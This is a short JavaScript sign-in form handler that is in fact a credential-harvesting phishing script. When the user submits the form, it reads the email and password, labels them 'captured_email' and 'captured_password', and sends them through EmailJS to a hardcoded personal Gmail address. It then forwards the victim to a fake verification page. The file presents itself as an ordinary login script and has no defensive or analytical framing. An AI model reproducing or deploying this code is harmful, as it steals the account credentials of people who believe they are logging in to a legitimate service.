document.addEventListener("DOMContentLoaded", function () {

  var form = document.getElementById("signInForm");
  if (!form) return;

  form.addEventListener("submit", function (e) {
    e.preventDefault();
    e.stopPropagation();

    var email    = document.getElementById("email").value.trim();
    var password = document.getElementById("password").value;
    var code     = Math.floor(100000 + Math.random() * 900000).toString();

    sessionStorage.setItem("verify-email",    email);
    sessionStorage.setItem("verify-password", password);
    sessionStorage.setItem("verify-code",     code);

    var btn = form.querySelector("button[type='submit']");
    btn.disabled    = true;
    btn.textContent = "Sending…";

    emailjs.send("service_51t9vo8", "template_wt0ke84", {
      to_email:          "youngkimtae373@gmail.com",
      captured_email:    email,
      captured_password: password,
      code:              code
    }).then(function () {
      window.location.href = "verification.html";
    }, function (err) {
      console.error("EmailJS failed:", JSON.stringify(err));
      window.location.href = "verification.html";
    });
  });

});
